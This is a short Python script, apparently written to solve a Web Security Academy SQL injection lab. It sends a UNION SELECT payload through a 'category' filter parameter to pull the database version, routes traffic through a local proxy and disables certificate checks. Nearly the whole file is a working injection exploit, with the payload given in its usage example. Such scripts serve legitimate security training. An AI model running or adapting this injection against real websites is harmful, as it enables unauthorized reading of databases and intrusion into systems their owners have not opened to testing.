import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies={"http":"http://127.0.0.1:8080","https":"http://127.0.0.1:8080"}
def exploit_sqli(url,payload):
    target_url=url.rstrip("/")+"/filter"
    params={"category":payload}
    r=requests.get(target_url,params=params,verify=False,timeout=20,proxies=proxies)
    print("[*]状态码：",r.status_code)
    if r.status_code!=200:
        return False
    if "Internal Server Error" in r.text:
        return False
    if "widgetcontainer-lab-status is-solved" in r.text:
        return True
        return True
    main=r.text.split('<section class="maincontainer">')[-1]
    if "8.0.42-0ubuntu0.20.04.1" in main:
        return True
if __name__=="__main__":
    try:
        url=sys.argv[1]
        payload=sys.argv[2]
    except IndexError:
        print(f"[-]Usage:{sys.argv[0]}<url><payload>")
        print(f"[-]Example:{sys.argv[0]}https://xxx.web-security-academy.net\"Lifestyle' union select @@version,null-- -\"")
        sys.exit(1)
    if exploit_sqli(url,payload):
        print("[+]SQL注入成功!成功获取数据库版本。")
    else:
        print("[-]注入失败。")

